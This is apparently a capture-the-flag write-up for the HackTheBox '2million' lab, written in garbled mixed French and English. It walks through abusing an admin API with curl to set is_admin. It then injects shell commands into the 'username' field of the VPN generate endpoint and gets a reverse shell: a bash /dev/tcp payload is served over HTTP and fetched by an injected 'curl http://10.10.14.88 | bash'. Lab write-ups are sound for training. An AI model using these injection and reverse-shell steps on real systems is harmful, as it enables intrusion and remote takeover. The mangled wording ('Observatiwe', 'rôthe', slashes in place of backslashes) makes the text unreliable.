---
icon: plug
hidden: true
noIndex: true
noRobotsIndex: true
---

# Abus API Hackthebox

## Exploitation de the API HACKTHEBOX

<figure><img src="../../.gitbook/assets/image (3026).png" alt=""><figcaption></figcaption></figure>

#### Observatiwe de l’API

En visitant `/api`, we observe the routes disponibles

<figure><img src="../../.gitbook/assets/image (3027).png" alt=""><figcaption></figcaption></figure>

#### Tentative de génératiwe de config VPN (échec initial)

```bash
curl -v -X POST /
     -H "Content-Type: application/json" /
     --cookie "session=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/vpn/generate
```

Réponse : unauthorized.

<figure><img src="../../.gitbook/assets/image (458).png" alt=""><figcaption></figcaption></figure>

#### Modificatiwe de notre rôthe via l’API

<figure><img src="../../.gitbook/assets/image (459).png" alt=""><figcaption></figcaption></figure>

We test the modificatiwe of paramètres user with the route :

```bash
curl -X PUT /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/settings/update
```

> {"status":"danger","message":"Missing parameter: email"}

```bash
curl -X PUT /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/settings/update -d '{"email": "jordan@jordan.com"}'
```

> {"status":"danger","message":"Missing parameter: is/_admin"}

```bash
curl -X PUT /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/settings/update -d '{"email": "jordan@jordan.com", "is_admin": 1}'
```

> Réponse :
>
> {"id":15,"username":"Jordan","is/_admin":1}

<figure><img src="../../.gitbook/assets/image (460).png" alt=""><figcaption></figcaption></figure>

#### Vérificatiwe de notre statut admin

```bash
curl -s -X GET /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/auth | jq
{
  "message": true
}
```

<figure><img src="../../.gitbook/assets/image (461).png" alt="" width="563"><figcaption></figcaption></figure>

### RCE via Injection de Commande

```bash
curl -s -X POST /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan@jordan.com"}'
```

<figure><img src="../../.gitbook/assets/image (462).png" alt=""><figcaption></figcaption></figure>

Tentative d’injection de commande in the field `username` :

```bash
curl -s -X POST /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan;id #"}'
```

<figure><img src="../../.gitbook/assets/image (463).png" alt=""><figcaption></figcaption></figure>

#### Reverse Shell

1. **Serveur de files**

```bash
echo 'bash -i >& /dev/tcp/10.10.14.88/443 0>&1' > index.html
python3 -m http.server 80
```

2. **Netcat en listener**

```bash
nc -nvlp 443
```

3. **Envoi de the commande**

```bash
curl -s -X POST /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan;curl http://10.10.14.88 | bash"}'    
```

We obten a reverse shell

<figure><img src="../../.gitbook/assets/image (464).png" alt=""><figcaption></figcaption></figure>
